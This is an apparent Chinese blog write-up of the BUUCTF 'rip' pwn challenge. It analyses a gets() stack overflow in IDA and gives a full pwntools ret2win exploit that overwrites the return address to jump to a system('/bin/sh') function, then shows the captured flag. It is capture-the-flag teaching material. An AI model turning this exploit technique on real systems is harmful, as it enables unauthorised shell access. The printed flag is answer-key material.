---
title: BUUCTF rip 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2text
  - ret2win
categories:
  - - CTF题解
    - Pwn
date: 2026-12-06 18:36:41
---


# BUUCTF rip 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| Arch | `amd64-64-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled on new kernels` |
| PIE | `No PIE (0x400000)` |
| Stack（执行权限） | `Executable` |
| RWX | `Has RWX segments` |
| Stripped | `No` |

## 0x01 思路

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char s[15]; // [rsp+1h] [rbp-Fh] BYREF

  puts(s: "please input");
  gets(a1: s);
  puts(s);
  puts(s: "ok,bye!!!");
  return 0;
}
```

在 `main` 的伪代码中可以看到，有 `gets()` 这个非常明显的 sink。其携带一个非常明显的信号：当前函数存在栈溢出漏洞。以 CTF 的视角看，不出意外，这就是一个 ret2text 甚至更简单的 ret2win 题目了。

扫一眼 `Function name` 窗口，发现使用了 `system()` 函数，还有一个 `fun` 函数

![image-20261206184452996](rip/image-20261206184452996.webp)

以 CTF 的视角看，`fun` 函数大概率就是能直接 getshell 的函数

```c
int fun()
{
  return system(command: "/bin/sh");
}
```

一看还确实如此。

但是以漏洞挖掘的视角看，我们还有一种方法，这个 `system()` 是一个很明确的 sink 函数。我们要看看哪里调用了 `system()` 函数。并查看是否可以利用

双击 `system` 函数，让 `IDA view-A` 跳转到其虚拟地址，然后按下 X 键交叉引用查看哪里调用了 system 函数

![image-20261206185657503](rip/image-20261206185657503.webp)

直接就能看到 `fun` 函数。

## 0x02 利用思路

我们确定了 `main` 函数中有 `gets` ，有栈溢出风险，且 `fun` 函数能明确 getshell，接下来我们要确定缓冲区距离栈底的偏移。两种确定方法：

第一种是看 IDA 伪代码的注释

```c
char s[15]; // [rsp+1h] [rbp-Fh] BYREF
```

`rbp` 是栈底，`[rbp-Fh]` 就表明当前缓冲区的首地址距离当前栈底有 0xF 的偏移

第二种是双击 s 这个变量，可以进入 IDA 提供的栈帧视图

![image-20261206190513063](rip/image-20261206190513063.webp)

其中的 `_QWORD __saved_registers;` 就是栈底，栈底的偏移是 +0x00，`s` 的偏移是 -0xF

也能算出来偏移是 0xF

从之前的保护检查中看到，基本上什么保护都没开，不需要什么保护绕过手段

`fun` 的虚拟地址是 `0x0000000000401186` ，但实际跳的是 `0x0000000000401187` ——中间那一个字节是 `push rbp`，跳过它直接开工。有以上信息就可以编写 exp

## 0x03 EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from os import path

from pwn import *

context(arch='amd64', os='linux')
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'
context.binary = './rip'
e = ELF('./rip')
libc = e.libc
# libc = ELF('')
host = "127.0.0.1"
port = 9999
if args['RE']:
    io = remote("122339bd334a90d3c1f948bb.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="122339bd334a90d3c1f948bb.tcp-ctf2.dasctf.com")
else:
    io = process('./rip')


def debug(gdbscript=''):
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)


def bp():
    if args.GDB:
        pause()


sa = lambda s, d: io.sendafter(s, d)
sla = lambda s, d: io.sendlineafter(s, d)
sl = lambda d: io.sendline(d)
sd = lambda d: io.send(d)
ru = lambda s: io.recvuntil(s)
rc = lambda n: io.recv(n)
rl = lambda: io.recvline()
ti = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))

def main():
    FUN = 0x0000000000401187

    payload = b'a' * (0xf + 0x8) + p64(FUN)
    sla(b"please input\n", payload)

if __name__ == "__main__":
    main()
    ti()
```

## 0x04 Flag

```
CTF2{b4daf378-99ab-454a-a556-16543866044d}
```
